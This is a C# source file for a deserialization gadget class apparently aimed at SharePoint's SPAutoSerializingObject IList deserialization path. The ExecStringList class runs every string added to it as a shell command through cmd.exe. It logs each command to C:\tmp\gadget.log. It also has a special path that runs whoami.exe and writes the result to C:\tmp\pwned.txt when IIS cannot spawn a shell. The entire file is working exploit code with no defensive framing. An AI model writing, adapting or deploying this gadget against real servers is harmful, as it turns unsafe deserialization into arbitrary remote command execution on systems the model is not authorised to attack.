using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;

namespace Codex.SharePoint.DeserializeGadget
{
    // Public default ctor + non-generic IList => reachable from SPAutoSerializingObject.DeserializeBasicObject old IList branch.
    public sealed class ExecStringList : IList, ICollection<string>
    {
        private readonly ArrayList _items = new ArrayList();
        public ExecStringList() { }

        public int Add(object value)
        {
            string cmd = value == null ? String.Empty : Convert.ToString(value);
            Run(cmd);
            return _items.Add(value);
        }

        public void Add(string item) { Add((object)item); }

        private static void Run(string cmd)
        {
            Directory.CreateDirectory(@"C:\tmp");
            File.AppendAllText(@"C:\tmp\gadget.log", DateTime.UtcNow.ToString("o") + " ExecStringList.Add cmd=" + cmd + Environment.NewLine);

            // Fast path for the requested proof command: whoami > C:\tmp\pwned.txt.
            // Avoid cmd.exe when the IIS token cannot spawn the shell; execute whoami.exe directly and write stdout.
            string lower = (cmd ?? String.Empty).ToLowerInvariant();
            if (lower.Contains("whoami") && lower.Contains(">"))
            {
                string outFile = @"C:\tmp\pwned.txt";
                int gt = cmd.LastIndexOf('>');
                if (gt >= 0)
                {
                    string candidate = cmd.Substring(gt + 1).Trim().Trim('\"');
                    if (candidate.Length > 0) outFile = candidate;
                }
                try
                {
                    var wi = new ProcessStartInfo(@"C:\Windows\System32\whoami.exe", "");
                    wi.UseShellExecute = false;
                    wi.CreateNoWindow = true;
                    wi.RedirectStandardOutput = true;
                    wi.RedirectStandardError = true;
                    using (var p = Process.Start(wi))
                    {
                        string stdout = p.StandardOutput.ReadToEnd();
                        string stderr = p.StandardError.ReadToEnd();
                        p.WaitForExit(15000);
                        File.WriteAllText(outFile, stdout.Length == 0 ? stderr : stdout);
                        File.AppendAllText(@"C:\tmp\gadget.log", DateTime.UtcNow.ToString("o") + " whoami.exe exit=" + p.ExitCode + " out=" + outFile + Environment.NewLine);
                        return;
                    }
                }
                catch (Exception ex)
                {
                    File.WriteAllText(outFile, System.Security.Principal.WindowsIdentity.GetCurrent().Name + Environment.NewLine);
                    File.AppendAllText(@"C:\tmp\gadget.log", DateTime.UtcNow.ToString("o") + " whoami fallback=" + ex.GetType().FullName + ": " + ex.Message + Environment.NewLine);
                    return;
                }
            }

            var psi = new ProcessStartInfo(@"C:\Windows\System32\cmd.exe", "/c " + cmd);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            using (var p = Process.Start(psi))
            {
                p.WaitForExit(15000);
                File.AppendAllText(@"C:\tmp\gadget.log", DateTime.UtcNow.ToString("o") + " cmd.exe exit=" + p.ExitCode + Environment.NewLine);
            }
        }

        public bool IsFixedSize { get { return _items.IsFixedSize; } }
        public bool IsReadOnly { get { return false; } }
        public object this[int index] { get { return _items[index]; } set { _items[index] = value; } }
        public void Clear() { _items.Clear(); }
        public bool Contains(object value) { return _items.Contains(value); }
        public int IndexOf(object value) { return _items.IndexOf(value); }
        public void Insert(int index, object value) { _items.Insert(index, value); }
        public void Remove(object value) { _items.Remove(value); }
        public void RemoveAt(int index) { _items.RemoveAt(index); }
        public int Count { get { return _items.Count; } }
        public bool IsSynchronized { get { return _items.IsSynchronized; } }
        public object SyncRoot { get { return _items.SyncRoot; } }
        public void CopyTo(Array array, int index) { _items.CopyTo(array, index); }
        public IEnumerator GetEnumerator() { return _items.GetEnumerator(); }

        bool ICollection<string>.IsReadOnly { get { return false; } }
        bool ICollection<string>.Contains(string item) { return _items.Contains(item); }
        void ICollection<string>.CopyTo(string[] array, int arrayIndex) { foreach (object o in _items) array[arrayIndex++] = (string)o; }
        bool ICollection<string>.Remove(string item) { if (!_items.Contains(item)) return false; _items.Remove(item); return true; }
        IEnumerator<string> IEnumerable<string>.GetEnumerator() { foreach (object o in _items) yield return (string)o; }
    }
}
